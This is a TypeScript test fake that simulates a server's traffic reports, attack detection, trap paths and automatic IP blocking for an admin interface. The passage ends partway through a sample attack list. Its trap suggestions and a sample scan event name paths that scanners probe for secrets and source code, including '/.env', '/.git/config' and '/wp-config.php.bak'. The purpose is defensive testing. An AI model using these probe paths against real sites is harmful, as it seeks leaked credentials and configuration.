import { FOR_GOOD, lookbackOf, stepsOf } from '../blockLadder';
import type {
  AttackDetails,
  AttackEventInfo,
  AttackKind,
  AttackQuery,
  AttackRequestInfo,
  AttackSettings,
  AttackSummary,
  AutoBlockSettings,
  BlockAddressRequest,
  BlockAddressResult,
  BlockedAddressInfo,
  BlockHistoryInfo,
  TrafficBreakdown,
  TrafficCount,
  TrafficDimension,
  TrafficDimensionPage,
  TrafficDimensionRequest,
  TrafficGranularity,
  TrafficLive,
  TrafficPoint,
  TrafficReport,
  TrafficReportRequest,
  TrafficSaveResult,
  TrafficSettings,
  TrafficStatus,
  TrafficTotals,
  TrapCheck,
  TrapInfo,
  TrapRequest,
  TrapSaveResult,
  TrapSkipped,
  TrapSuggestion,
  TrapsInfo,
} from '../protocol/generated/Runova.ServerCore.Contracts';
import {
  checkAttackSettings,
  checkAutoBlock,
  checkNetwork,
  checkTrafficSettings,
  checkTrapPath,
  DEFAULT_THRESHOLDS,
} from '../trafficValidation';

/** An automatic block as the core's block history keeps it (T034). */
interface FakeBlockHistory extends BlockHistoryInfo {
  network: string;
  forgiven: boolean;
}

/**
 * Website traffic and attacks on the pretend server (E109, E110). Values follow the real core's
 * conventions: browsers without a version, devices as Desktop, Mobile and Tablet, cities as
 * "City, CC", T1 for Tor, XX for unknown and "Other" for values past the ones kept. Reports are made up but follow
 * the shape of real traffic (a daily curve, quieter weekends, a long tail of pages, more desktop
 * than mobile) and are the same for the same request, so tests can count on them. Everything adds
 * up: the series sums to the totals, and each breakdown to what it is a share of. Settings are
 * checked with the same rules the form uses, as the core checks them.
 */

const HOUR = 3_600_000;
const DAY = 86_400_000;

/** How the core names an attack kind in an automatic block's reason. */
const KIND_NAMES: Record<AttackKind, string> = {
  scan: 'Scan',
  bruteForce: 'Brute force',
  flood: 'Flood',
  injection: 'Injection',
  shell: 'Web shell',
  trap: 'Trap path',
  firewall: 'Firewall',
};

/** Weighted values for each breakdown, most common first. */
const DIMENSIONS: Record<TrafficDimension, ReadonlyArray<readonly [string, number]>> = {
  page: [
    ['/', 30],
    ['/pricing', 12],
    ['/blog/how-we-cut-our-cloud-bill', 9],
    ['/docs/getting-started', 8],
    ['/about', 5],
    ['/blog/postgres-backups-that-work', 4],
    ['/contact', 3],
    ['/changelog', 3],
    ['/docs/deploy', 2],
    ['/careers', 1],
  ],
  entryPage: [
    ['/', 46],
    ['/blog/how-we-cut-our-cloud-bill', 16],
    ['/pricing', 11],
    ['/docs/getting-started', 9],
    ['/blog/postgres-backups-that-work', 6],
    ['/about', 3],
  ],
  referrer: [
    ['google.com', 31],
    ['news.ycombinator.com', 9],
    ['github.com', 6],
    ['duckduckgo.com', 4],
    ['bing.com', 3],
    ['x.com', 2],
    ['reddit.com', 2],
  ],
  browser: [
    ['Chrome', 46],
    ['Safari', 21],
    ['Firefox', 10],
    ['Edge', 9],
    ['Samsung Internet', 4],
    ['Opera', 2],
  ],
  operatingSystem: [
    ['Windows', 34],
    ['macOS', 22],
    ['iOS', 19],
    ['Android', 17],
    ['Linux', 6],
    ['ChromeOS', 1],
  ],
  device: [
    ['Desktop', 61],
    ['Mobile', 34],
    ['Tablet', 5],
  ],
  country: [
    ['US', 31],
    ['DE', 12],
    ['GB', 9],
    ['IN', 8],
    ['FR', 6],
    ['CA', 5],
    ['NL', 4],
    ['BR', 4],
    ['JP', 3],
    ['IR', 3],
    ['AU', 2],
    ['SE', 2],
    ['T1', 0.6],
    ['XX', 1],
    ['Other', 0.8],
  ],
  city: [
    ['New York, US', 9],
    ['Berlin, DE', 7],
    ['London, GB', 6],
    ['Toronto, CA', 3],
    ['Amsterdam, NL', 3],
    ['Mumbai, IN', 3],
  ],
  statusCode: [
    ['200', 82],
    ['304', 8],
    ['404', 4],
    ['301', 3],
    ['403', 1],
    ['500', 0.4],
  ],
  bot: [
    ['Googlebot', 34],
    ['Bingbot', 18],
    ['AhrefsBot', 14],
    ['GPTBot', 11],
    ['facebookexternalhit', 6],
    ['Applebot', 4],
  ],
};

/** "See all" has more than the top 50: a tail of blog posts behind the pages. */
function fullList(dimension: TrafficDimension): ReadonlyArray<readonly [string, number]> {
  if (dimension !== 'page') return DIMENSIONS[dimension];
  const tail = Array.from(
    { length: 80 },
    (_, i) => [`/blog/post-${i + 1}`, 0.9 / (i + 1)] as const,
  );
  return [...DIMENSIONS.page, ...tail];
}

/** A number from 0 to 1 that depends only on the seed. */
function noise(seed: number): number {
  let x = Math.imul(seed ^ 0x9e3779b9, 0x85ebca6b);
  x ^= x >>> 13;
  x = Math.imul(x, 0xc2b2ae35);
  x ^= x >>> 16;
  return (x >>> 0) / 2 ** 32;
}

function salt(siteId: string | undefined): number {
  let hash = 7;
  for (const char of siteId ?? '*') hash = (hash * 31 + char.charCodeAt(0)) | 0;
  return hash;
}

function scale(siteId: string | undefined): number {
  return siteId === undefined ? 1 : 0.35 + noise(salt(siteId)) * 0.5;
}

/** Page views in one hour: busy afternoons, quiet nights, softer weekends. */
function hourlyPageViews(start: number, siteId: string | undefined): number {
  const date = new Date(start);
  const hour = date.getUTCHours();
  const weekend = date.getUTCDay() === 0 || date.getUTCDay() === 6;
  const curve = 0.18 + Math.max(0, Math.sin(((hour - 6) / 24) * 2 * Math.PI)) * 0.95;
  const wobble = 0.8 + noise(Math.floor(start / HOUR) ^ salt(siteId)) * 0.4;
  return Math.round(140 * scale(siteId) * curve * wobble * (weekend ? 0.68 : 1));
}

/** Where each bucket starts: hours, days, weeks from Monday, calendar months (UTC). */
export function trafficBuckets(
  from: number,
  to: number,
  granularity: TrafficGranularity,
): number[] {
  const starts: number[] = [];
  const first = new Date(from);
  let at: number;
  if (granularity === 'hour') at = Math.floor(from / HOUR) * HOUR;
  else if (granularity === 'day') at = Math.floor(from / DAY) * DAY;
  else if (granularity === 'week') {
    const day = Math.floor(from / DAY) * DAY;
    at = day - ((new Date(day).getUTCDay() + 6) % 7) * DAY;
  } else at = Date.UTC(first.getUTCFullYear(), first.getUTCMonth(), 1);
  while (at < to) {
    starts.push(at);
    if (granularity === 'hour') at += HOUR;
    else if (granularity === 'day') at += DAY;
    else if (granularity === 'week') at += 7 * DAY;
    else {
      const next = new Date(at);
      at = Date.UTC(next.getUTCFullYear(), next.getUTCMonth() + 1, 1);
    }
  }
  return starts;
}

function pointFrom(start: number, pageViews: number): TrafficPoint {
  const visits = Math.round(pageViews / 2.9);
  const requests = Math.round(pageViews * 4.2);
  return {
    startUnixMs: start,
    visitors: Math.round(visits * 0.78),
    visits,
    pageViews,
    requests,
    botRequests: Math.round(requests * 0.22),
    bytes: requests * 48_000,
    status4xx: Math.round(requests * 0.035),
    status5xx: Math.round(requests * 0.004),
  };
}

function series(
  from: number,
  to: number,
  granularity: TrafficGranularity,
  siteId: string | undefined,
  factor: number,
): TrafficPoint[] {
  const starts = trafficBuckets(from, to, granularity);
  return starts.map((start, index) => {
    const end = Math.min(starts[index + 1] ?? to, to);
    let views = 0;
    for (let hour = Math.max(start, Math.floor(from / HOUR) * HOUR); hour < end; hour += HOUR) {
      views += hourlyPageViews(hour, siteId);
    }
    return pointFrom(start, Math.round(views * factor));
  });
}

function totalsOf(points: TrafficPoint[]): TrafficTotals {
  const sum = (pick: (point: TrafficPoint) => number) =>
    points.reduce((total, point) => total + pick(point), 0);
  const visits = sum((point) => point.visits);
  const requests = sum((point) => point.requests);
  const status3xx = Math.round(requests * 0.06);
  const status4xx = sum((point) => point.status4xx);
  const status5xx = sum((point) => point.status5xx);
  return {
    // People come back, so fewer are unique over the range than in each bucket added up.
    visitors: Math.round(sum((point) => point.visitors) * 0.7),
    visits,
    pageViews: sum((point) => point.pageViews),
    requests,
    botRequests: sum((point) => point.botRequests),
    bytes: sum((point) => point.bytes),
    bounces: Math.round(visits * 0.42),
    visitSeconds: visits * 134,
    status2xx: Math.max(0, requests - status3xx - status4xx - status5xx),
    status3xx,
    status4xx,
    status5xx,
    averageResponseMs: requests > 0 ? 38.5 : 0,
    p95ResponseMs: requests > 0 ? 212 : 0,
  };
}

/** Shares a total out by weight, the rounding left on the first value. */
function spread(values: ReadonlyArray<readonly [string, number]>, total: number): TrafficCount[] {
  if (total <= 0) return [];
  const weight = values.reduce((sum, [, w]) => sum + w, 0);
  const counts = values.map(([value, w]) => ({ value, count: Math.floor((total * w) / weight) }));
  counts[0].count += total - counts.reduce((sum, item) => sum + item.count, 0);
  return counts.filter((item) => item.count > 0);
}

function breakdownTotal(dimension: TrafficDimension, totals: TrafficTotals): number {
  if (dimension === 'entryPage') return totals.visits;
  if (dimension === 'statusCode') return totals.requests;
  if (dimension === 'bot') return totals.botRequests;
  if (dimension === 'city') return Math.round(totals.pageViews * 0.31);
  return totals.pageViews;
}

function hourOfWeek(pageViews: number): number[] {
  const weights = Array.from({ length: 168 }, (_, index) => {
    const day = Math.floor(index / 24);
    const hour = index % 24;
    const curve = 0.12 + Math.max(0, Math.sin(((hour - 6) / 24) * 2 * Math.PI));
    return curve * (day >= 5 ? 0.65 : 1);
  });
  const sum = weights.reduce((total, w) => total + w, 0);
  return weights.map((w) => Math.round((pageViews * w) / sum));
}

const EMPTY_TOTALS = totalsOf([]);

/** A report as the core would give one; `empty` for a server that has counted nothing yet. */
export function fakeTrafficReport(
  request: TrafficReportRequest,
  options: { empty?: boolean; enabled?: boolean; timeZone?: string } = {},
): TrafficReport {
  const factor = options.empty ? 0 : 1;
  const points = series(
    request.fromUnixMs,
    request.toUnixMs,
    request.granularity,
    request.siteId,
    factor,
  );
  const totals = totalsOf(points);
  const span = request.toUnixMs - request.fromUnixMs;
  const report: TrafficReport = {
    ...(request.siteId ? { siteId: request.siteId } : {}),
    fromUnixMs: request.fromUnixMs,
    toUnixMs: request.toUnixMs,
    granularity: request.granularity,
    timeZone: options.timeZone ?? 'UTC',
    totals,
    series: points,
    breakdowns: (Object.keys(DIMENSIONS) as TrafficDimension[]).map(
      (dimension): TrafficBreakdown => {
        const total = breakdownTotal(dimension, totals);
        return { dimension, top: spread(DIMENSIONS[dimension], total).slice(0, 50), total };
      },
    ),
    hourOfWeek: hourOfWeek(totals.pageViews),
    countrySources: {
      cloudflare: Math.round(totals.pageViews * 0.82),
      dbIp: totals.pageViews - Math.round(totals.pageViews * 0.82),
      unknown: 0,
    },
    enabled: options.enabled ?? true,
    collectingSinceUnixMs: request.fromUnixMs - 400 * DAY,
  };
  if (request.compare) {
    const previous = series(
      request.fromUnixMs - span,
      request.fromUnixMs,
      request.granularity,
      request.siteId,
      factor * 0.86,
    );
    const aligned = points.map(
      (point, index) => previous[index] ?? pointFrom(point.startUnixMs - span, 0),
    );
    report.previous = totalsOf(aligned);
    report.previousSeries = aligned;
  }
  return report;
}

export interface FakeTrafficSite {
  siteId: string;
  domains: string[];
  /** Looks like WordPress, so its sign-in and admin pages take no trap (T035). */
  wordPress?: boolean;
}

/** A trap as the core keeps it (T035). */
interface FakeTrap {
  id: number;
  siteId: string;
  path: string;
  prefix: boolean;
  createdBy: string;
  createdAtUnixMs: number;
}

/** Paths real visitors got answers from over the last 7 days, as the core counts them (T035). */
export interface FakeRealVisits {
  siteId: string;
  path: string;
  requests: number;
  visitors: number;
}

const MAX_TRAPS = 50;

const WORDPRESS_PAGES: readonly TrapSuggestion[] = [
  {
    path: '/wp-login.php',
    prefix: false,
    why: "WordPress's sign-in page. This site is not WordPress, so only scanners ask for it.",
  },
  {
    path: '/wp-admin',
    prefix: true,
    why: "WordPress's admin pages, which this site does not have.",
  },
];

const EVERYWHERE: readonly TrapSuggestion[] = [
  {
    path: '/phpmyadmin',
    prefix: true,
    why: 'phpMyAdmin, a database tool scanners look for on every server.',
  },
  {
    path: '/.git/config',
    prefix: false,
    why: "A Git folder's settings. Scanners ask for it to download a site's source.",
  },
];

/** Whether a request for `requested` walks into the trap, matched as the core matches it. */
export function trapMatches(requested: string, trap: string, prefix: boolean): boolean {
  const checked = checkTrapPath(requested.split('?')[0] ?? '');
  if (!checked.ok) return false;
  const path = checked.value;
  return path === trap || (prefix && path.startsWith(`${trap}/`));
}

function plural(count: number, one: string, many: string): string {
  return `${count.toLocaleString('en-US')} ${count === 1 ? one : many}`;
}

export class FakeTraffic {
  settings: TrafficSettings = {
    enabled: false,
    countries: true,
    excludedSites: [],
    hourlyRetentionDays: 90,
    dailyRetentionDays: 730,
    timeZone: 'UTC',
    readExistingLogs: false,
  };
  attackSettings: AttackSettings = {
    enabled: true,
    thresholds: { ...DEFAULT_THRESHOLDS },
    allowlist: [],
    eventRetentionDays: 30,
  };
  autoBlock: AutoBlockSettings = {
    enabled: false,
    kinds: ['scan', 'bruteForce'],
    minutes: 60,
    maxBlocked: 1000,
    steps: [60, 1440, 10080],
    lookbackDays: 30,
  };
  /** Every automatic block, kept after the block goes, so a returning address climbs the ladder. */
  readonly history: FakeBlockHistory[] = [];
  /** Sites whose snippet turns access_log off. */
  loggingOff = new Set<string>();
  /** What `deleteData` was asked to delete, `*` for every site. */
  readonly deleted: string[] = [];
  /** While true every report is empty, as on a server that has counted nothing yet. */
  empty = false;
  /** While true GetAttack is unknown, as on a core from before attack details (E126). */
  detailsMissing = false;
  /** While true the newest attack is a web shell hunt on blog, one of whose paths answered (T030). */
  shellAttack = false;
  geoDatabaseReady = true;
  blocks: BlockedAddressInfo[] = [];
  /** Real visitors per path over the last 7 days (T035): a trap on one of these is refused. */
  realVisits: FakeRealVisits[] = [
    { siteId: 'blog', path: '/members/login', requests: 310, visitors: 42 },
  ];
  /** What the traps caught, newest first, as trap attacks (T035). */
  readonly trapCatches: AttackEventInfo[] = [];
  private traps: FakeTrap[] = [];
  private nextTrapId = 1;
  private nextCatchId = 100;
  private nextBlockId = 1;
  private changed: { at: number; by: string } | null = null;

  constructor(
    private readonly deps: {
      now: () => number;
      userName: () => string;
      sites: () => FakeTrafficSite[];
    },
  ) {}

  status(): TrafficStatus {
    return {
      settings: { ...this.settings, excludedSites: [...this.settings.excludedSites] },
      attacks: {
        ...this.attackSettings,
        thresholds: { ...this.attackSettings.thresholds },
        allowlist: [...this.attackSettings.allowlist],
      },
      autoBlock: {
        ...this.autoBlock,
        kinds: [...this.autoBlock.kinds],
        ...(this.autoBlock.steps ? { steps: [...this.autoBlock.steps] } : {}),
      },
      sites: this.deps.sites().map((site) => ({
        siteId: site.siteId,
        domains: [...site.domains],
        excluded: this.settings.excludedSites.includes(site.siteId),
        loggingOff: this.loggingOff.has(site.siteId),
        ...(this.settings.enabled ? { lastLineAtUnixMs: this.deps.now() - 4000 } : {}),
      })),
      geoDatabaseReady: this.geoDatabaseReady,
      storageBytes: 12_582_912,
      defaultTimeZone: 'UTC',
      ...(this.settings.enabled ? { collectingSinceUnixMs: this.deps.now() - 400 * DAY } : {}),
      ...(this.geoDatabaseReady
        ? { geoDatabaseUpdatedAtUnixMs: this.deps.now() - 3 * DAY }
        : { geoDatabaseProblem: 'The country database has not been downloaded yet.' }),
      ...(this.changed ? { changedAtUnixMs: this.changed.at, changedBy: this.changed.by } : {}),
    };
  }

  report(request: TrafficReportRequest): TrafficReport {
    const gone =
      this.deleted.includes('*') ||
      (request.siteId !== undefined && this.deleted.includes(request.siteId));
    return fakeTrafficReport(request, {
      empty: this.empty || gone,
      enabled: this.settings.enabled,
      timeZone: this.settings.timeZone,
    });
  }

  dimension(request: TrafficDimensionRequest): TrafficDimensionPage {
    const report = this.report({
      ...request,
      granularity: 'day',
      compare: false,
    });
    const total = breakdownTotal(request.dimension, report.totals);
    const search = request.search?.toLowerCase();
    const all = spread(fullList(request.dimension), total).filter(
      (item) => !search || item.value.toLowerCase().includes(search),
    );
    return {
      dimension: request.dimension,
      items: all.slice(request.offset, request.offset + request.limit),
      total,
      totalItems: all.length,
    };
  }

  live(siteId: string | undefined): TrafficLive {
    return {
      atUnixMs: this.deps.now(),
      visitorsNow: siteId ? 4 : 11,
      requestsLastMinute: siteId ? 38 : 112,
      pagesNow: [
        { value: '/', count: 5 },
        { value: '/pricing', count: 3 },
      ],
    };
  }

  saveSettings(settings: TrafficSettings): TrafficSaveResult {
    const problems = checkTrafficSettings(settings);
    if (problems.length > 0) return { problems };
    this.settings = {
      ...settings,
      excludedSites: [...settings.excludedSites],
      readExistingLogs: false,
    };
    this.touch();
    return { problems: [], status: this.status() };
  }

  deleteData(siteId: string | null): TrafficStatus {
    this.deleted.push(siteId ?? '*');
    this.touch();
    return this.status();
  }

  saveAttackSettings(settings: AttackSettings): TrafficSaveResult {
    const problems = checkAttackSettings(settings);
    if (problems.length > 0) return { problems };
    this.attackSettings = {
      ...settings,
      thresholds: { ...settings.thresholds },
      allowlist: settings.allowlist.map((entry) => entry.trim().toLowerCase()),
    };
    this.touch();
    return { problems: [], status: this.status() };
  }

  saveAutoBlock(settings: AutoBlockSettings): TrafficSaveResult {
    const problems = checkAutoBlock(settings);
    if (problems.length > 0) return { problems };
    // A client from before the ladder sends only minutes: the first step changes, the rest stays.
    const steps = settings.steps
      ? [...settings.steps]
      : settings.minutes === FOR_GOOD
        ? [FOR_GOOD]
        : [
            settings.minutes,
            ...stepsOf(this.autoBlock)
              .slice(1)
              .filter((step) => step === FOR_GOOD || step > settings.minutes),
          ];
    this.autoBlock = {
      ...settings,
      kinds: [...settings.kinds],
      steps,
      minutes: steps[0],
      lookbackDays: settings.lookbackDays ?? lookbackOf(this.autoBlock),
    };
    this.touch();
    return { problems: [], status: this.status() };
  }

  attacks(query: AttackQuery): AttackSummary {
    const now = this.deps.now();
    const from = query.fromUnixMs ?? now - 7 * DAY;
    const to = query.toUnixMs ?? now;
    const blocked = new Set(this.blocks.map((block) => block.network));
    const events = this.recent(now)
      .filter((event) => !query.siteId || event.siteId === query.siteId)
      .filter((event) => event.lastSeenAtUnixMs >= from && event.firstSeenAtUnixMs < to)
      .map((event) => ({ ...event, blocked: blocked.has(event.address) }))
      .slice(0, query.limit);
    const byDay = to - from > 3 * DAY;
    const step = byDay ? DAY : HOUR;
    const series = [];
    for (let at = Math.floor(from / step) * step; at < to; at += step) {
      const seed = Math.floor(at / step) ^ salt(query.siteId);
      series.push({
        startUnixMs: at,
        scan: Math.round(noise(seed) * (byDay ? 40 : 4)),
        bruteForce: Math.round(noise(seed + 1) * (byDay ? 16 : 2)),
        flood: noise(seed + 2) > 0.85 ? 1 : 0,
        injection: Math.round(noise(seed + 3) * (byDay ? 6 : 1)),
        shell: noise(seed + 4) > 0.9 ? 1 : 0,
        trap: noise(seed + 5) > 0.93 ? 1 : 0,
        firewall: 0,
      });
    }
    return {
      events,
      series,
      addresses: new Set(events.map((event) => event.address)).size,
      blocked: events.filter((event) => event.blocked).length,
    };
  }

  /** The attacks of the last day, newest first. */
  private recent(now: number): AttackEventInfo[] {
    const samples = this.shellAttack
      ? [shellAttack(now), ...sampleAttacks(now)]
      : sampleAttacks(now);
    return [...this.trapCatches, ...samples];
  }

  /** A site's traps, what they caught and the suggested ones it lacks (T035). */
  listTraps(siteId: string): TrapsInfo {
    const site = this.siteOf(siteId);
    const catches = this.trapCatches.filter((event) => event.siteId === siteId);
    const traps: TrapInfo[] = this.traps
      .filter((trap) => trap.siteId === siteId)
      .map((trap) => {
        const caught = catches.filter((event) =>
          event.samplePaths.some((path) => trapMatches(path, trap.path, trap.prefix)),
        );
        return {
          id: trap.id,
          path: trap.path,
          prefix: trap.prefix,
          caught: new Set(caught.map((event) => event.address)).size,
          createdAtUnixMs: trap.createdAtUnixMs,
          createdBy: trap.createdBy,
          ...(caught.length > 0
            ? { lastCaughtAtUnixMs: Math.max(...caught.map((event) => event.lastSeenAtUnixMs)) }
            : {}),
        };
      });
    const blocked = new Set(this.blocks.map((block) => block.network));
    return {
      siteId,
      traps,
      addressesCaught: new Set(catches.map((event) => event.address)).size,
      recent: catches.slice(0, 10).map((event) => ({
        attackId: event.id,
        address: event.address,
        path: (event.samplePaths[0] ?? '/').split('?')[0] ?? '/',
        atUnixMs: event.lastSeenAtUnixMs,
        count: event.count,
        blocked: blocked.has(event.address),
        ...(event.country ? { country: event.country } : {}),
      })),
      suggested: this.suggested(site),
      detectionOn: this.attackSettings.enabled,
      maxTraps: MAX_TRAPS,
      wordPress: site.wordPress ?? false,
    };
  }

  /** Whether the path can be a trap on the site, with its real visitors, in the core's words (T035). */
  checkTrap(request: TrapRequest): TrapCheck {
    const site = this.siteOf(request.siteId);
    const shape = checkTrapPath(request.path);
    if (!shape.ok)
      return { prefix: request.prefix, requests: 0, visitors: 0, problem: shape.reason };
    const path = shape.value;
    const none = { path, prefix: request.prefix, requests: 0, visitors: 0 };
    if (this.settings.excludedSites.includes(site.siteId)) {
      return {
        ...none,
        problem:
          'This site is left out of traffic and detection, so a trap there would catch nobody. Take it back in under Traffic settings first.',
      };
    }
    if (
      site.wordPress &&
      (trapMatches('/wp-login.php', path, request.prefix) ||
        trapMatches('/wp-admin', path, request.prefix) ||
        path.startsWith('/wp-admin/'))
    ) {
      return {
        ...none,
        problem:
          'This site looks like WordPress, and this is its sign-in or admin page, so its own people use it.',
      };
    }
    const used = this.realVisits.filter(
      (entry) =>
        entry.siteId === site.siteId &&
        (entry.path === path || (request.prefix && entry.path.startsWith(`${path}/`))),
    );
    const requests = used.reduce((sum, entry) => sum + entry.requests, 0);
    if (requests === 0) return none;
    const visitors = used.reduce((sum, entry) => sum + entry.visitors, 0);
    const where = request.prefix ? 'from under this path' : 'from this path';
    return {
      path,
      prefix: request.prefix,
      requests,
      visitors,
      problem: `${plural(visitors, 'visitor', 'visitors')} got an answer ${where} in the last 7 days (${plural(requests, 'request', 'requests')}), so a trap here would catch real visitors.`,
    };
  }

  addTrap(request: TrapRequest): TrapSaveResult {
    const check = this.checkTrap(request);
    const problem = this.refusal(request.siteId, check);
    if (problem) return { problems: [problem] };
    this.keep(request.siteId, check.path ?? '', request.prefix);
    return { problems: [], traps: this.listTraps(request.siteId) };
  }

  addSuggestedTraps(siteId: string): TrapSaveResult {
    const skipped: TrapSkipped[] = [];
    for (const suggestion of this.suggested(this.siteOf(siteId))) {
      const check = this.checkTrap({ siteId, path: suggestion.path, prefix: suggestion.prefix });
      const problem = this.refusal(siteId, check);
      if (problem)
        skipped.push({ path: suggestion.path, prefix: suggestion.prefix, reason: problem });
      else this.keep(siteId, check.path ?? '', suggestion.prefix);
    }
    return { problems: [], traps: this.listTraps(siteId), skipped };
  }

  removeTrap(siteId: string, trapId: number): TrapSaveResult {
    this.siteOf(siteId);
    const before = this.traps.length;
    this.traps = this.traps.filter((trap) => !(trap.id === trapId && trap.siteId === siteId));
    if (this.traps.length === before) return { problems: ['There is no such trap.'] };
    return { problems: [], traps: this.listTraps(siteId) };
  }

  /**
   * One request for `path` on the site from `address`, as the core's tailer would read it (T035):
   * a trap it walks into raises a trap attack, and auto-block with Trap ticked blocks the address.
   * Returns the attack, or null when no trap matched.
   */
  catchTrap(
    siteId: string,
    address: string,
    path: string,
    country?: string,
  ): AttackEventInfo | null {
    const site = this.siteOf(siteId);
    if (!this.attackSettings.enabled) return null;
    const trap = this.traps.find(
      (candidate) =>
        candidate.siteId === siteId && trapMatches(path, candidate.path, candidate.prefix),
    );
    if (!trap) return null;
    // The tailer reads the line a moment after the request.
    const at = this.deps.now() - 1000;
    const event: AttackEventInfo = {
      id: this.nextCatchId++,
      siteId,
      kind: 'trap',
      address,
      firstSeenAtUnixMs: at,
      lastSeenAtUnixMs: at,
      count: 1,
      samplePaths: [path],
      blocked: false,
      ...(country ? { country } : {}),
    };
    this.trapCatches.unshift(event);
    if (this.autoBlock.enabled && this.autoBlock.kinds.includes('trap')) {
      this.autoBlockAddress(address, 'trap', site.domains[0] ?? siteId);
    }
    return event;
  }

  private siteOf(siteId: string): FakeTrafficSite {
    const site = this.deps.sites().find((candidate) => candidate.siteId === siteId);
    if (!site) throw new Error('There is no such website.');
    return site;
  }

  private suggested(site: FakeTrafficSite): TrapSuggestion[] {
    const suited = site.wordPress ? EVERYWHERE : [...WORDPRESS_PAGES, ...EVERYWHERE];
    return suited
      .filter(
        (suggestion) =>
          !this.traps.some(
            (trap) =>
              trap.siteId === site.siteId &&
              trap.path === suggestion.path &&
              trap.prefix === suggestion.prefix,
          ),
      )
      .map((suggestion) => ({ ...suggestion }));
  }

  private refusal(siteId: string, check: TrapCheck): string | null {
    if (check.problem) return check.problem;
    const mine = this.traps.filter((trap) => trap.siteId === siteId);
    if (mine.some((trap) => trap.path === check.path && trap.prefix === check.prefix)) {
      return 'This trap is already set.';
    }
    return mine.length >= MAX_TRAPS
      ? `A site can have at most ${MAX_TRAPS} traps. Remove one first.`
      : null;
  }

  private keep(siteId: string, path: string, prefix: boolean): void {
    this.traps.push({
      id: this.nextTrapId++,
      siteId,
      path,
      prefix,
      createdBy: this.deps.userName(),
      createdAtUnixMs: this.deps.now(),
    });
  }

  /** One attack in full: requests made up from its sample paths, as the core would have kept them. */
  attack(id: number): AttackDetails {
    if (this.detailsMissing) throw new Error('Method does not exist.');
    const now = this.deps.now();
    const blocked = new Set(this.blocks.map((block) => block.network));
    const all = [...this.recent(now), ...earlierAttacks(now)].map((event) => ({
      ...event,
      blocked: blocked.has(event.address),
    }));
    const event = all.find((candidate) => candidate.id === id);
    if (!event) throw new Error('There is no such attack. It may have been pruned.');
    const requests = sampleRequests(event);
    return {
      event,
      requests,
      statuses: tally(requests.map((request) => String(request.status))),
      agents: tally(requests.flatMap((request) => (request.userAgent ? [request.userAgent] : []))),
      related: all
        .filter((other) => other.address === event.address && other.id !== event.id)
        .sort((a, b) => b.lastSeenAtUnixMs - a.lastSeenAtUnixMs),
    };
  }

  /** As the core lists them: each with the newest attack kept from it, and its country. */
  blocked(): BlockedAddressInfo[] {
    const now = this.deps.now();
    const attacks = [...this.recent(now), ...earlierAttacks(now)];
    return this.blocks.map((block) => {
      const attack = attacks
        .filter((event) => event.address === block.network)
        .sort((a, b) => b.lastSeenAtUnixMs - a.lastSeenAtUnixMs)[0];
      const country = attack?.country ?? block.country;
      return {
        ...block,
        ...(country ? { country } : {}),
        ...(attack ? { attack: { ...attack, blocked: true } } : {}),
        ...this.offences(block),
      };
    });
  }

  /** Which offence a block is and the earlier blocks that still count, as the core works them out. */
  private offences(block: BlockedAddressInfo): Pick<BlockedAddressInfo, 'offence' | 'earlier'> {
    const since = this.deps.now() - lookbackOf(this.autoBlock) * DAY;
    const mine = this.history.filter((entry) => entry.network === block.network && !entry.forgiven);
    // The newest entry that began with the block is its own; tests often keep the clock still.
    const own = [...mine]
      .reverse()
      .find((entry) => entry.startedAtUnixMs === block.createdAtUnixMs);
    const earlier = mine
      .filter(
        (entry) =>
          entry !== own &&
          entry.startedAtUnixMs <= block.createdAtUnixMs &&
          entry.startedAtUnixMs > since,
      )
      .sort((a, b) => b.startedAtUnixMs - a.startedAtUnixMs)
      .map(({ network: _network, forgiven: _forgiven, ...info }) => info);
    return { offence: own?.offence ?? 0, earlier };
  }

  /**
   * Auto-block as the core does it (T034): the address is blocked for the step of the ladder its
   * offence takes, and the block is kept in the history.
   */
  autoBlockAddress(network: string, kind: AttackKind, siteName: string): BlockedAddressInfo {
    const now = this.deps.now();
    const since = now - lookbackOf(this.autoBlock) * DAY;
    const steps = stepsOf(this.autoBlock);
    const offence =
      this.history.filter(
        (entry) => entry.network === network && !entry.forgiven && entry.startedAtUnixMs > since,
      ).length + 1;
    const minutes = steps[Math.min(offence, steps.length) - 1];
    const reason = `${KIND_NAMES[kind]} on ${siteName}`;
    const expiresAtUnixMs = minutes === FOR_GOOD ? undefined : now + minutes * 60_000;
    this.blocks = this.blocks.filter((block) => block.network !== network);
    const block: BlockedAddressInfo = {
      id: this.nextBlockId++,
      network,
      reason,
      automatic: true,
      createdAtUnixMs: now,
      ...(expiresAtUnixMs === undefined ? {} : { expiresAtUnixMs }),
    };
    this.blocks.push(block);
    this.history.push({
      network,
      offence,
      reason,
      kind,
      startedAtUnixMs: now,
      ...(expiresAtUnixMs === undefined ? {} : { endedAtUnixMs: expiresAtUnixMs }),
      forgiven: false,
    });
    return { ...block, ...this.offences(block) };
  }

  block(request: BlockAddressRequest): BlockAddressResult {
    const network = checkNetwork(request.network);
    if (!network.ok) return { problems: [network.reason] };
    if (this.blocks.some((block) => block.network === network.value)) {
      return { problems: [`${network.value} is already blocked.`] };
    }
    const now = this.deps.now();
    const block: BlockedAddressInfo = {
      id: this.nextBlockId++,
      network: network.value,
      reason: request.reason?.trim() || 'Blocked by hand',
      automatic: false,
      createdAtUnixMs: now,
      createdBy: this.deps.userName(),
      ...(request.siteId ? { siteId: request.siteId } : {}),
      ...(request.minutes ? { expiresAtUnixMs: now + request.minutes * 60_000 } : {}),
    };
    this.blocks.push(block);
    return { problems: [], blocked: { ...block } };
  }

  /** Lets the address in. Forgiving also resets its count, so its next offence is the first (T034). */
  unblock(blockId: number, forgive = false): void {
    const index = this.blocks.findIndex((block) => block.id === blockId);
    if (index < 0) throw new Error('That address is not blocked any more.');
    const [block] = this.blocks.splice(index, 1);
    const now = this.deps.now();
    for (const entry of this.history) {
      if (entry.network !== block.network) continue;
      if (entry.endedAtUnixMs === undefined || entry.endedAtUnixMs > now) entry.endedAtUnixMs = now;
      if (forgive) entry.forgiven = true;
    }
  }

  private touch(): void {
    this.changed = { at: this.deps.now(), by: this.deps.userName() };
  }
}

/** Four attacks of the last day, one of each kind, as the core's attack log would hold them. */
export function sampleAttacks(now: number): AttackEventInfo[] {
  return [
    {
      id: 41,
      siteId: 'blog',
      kind: 'scan',
      address: '198.51.100.23',
      firstSeenAtUnixMs: now - 3 * HOUR,
      lastSeenAtUnixMs: now - 2 * 60_000,
      count: 412,
      samplePaths: ['/.env', '/.git/config', '/wp-config.php.bak', '/phpmyadmin/'],
      blocked: false,
      country: 'NL',
    },
    {
      id: 40,
      siteId: 'shop',
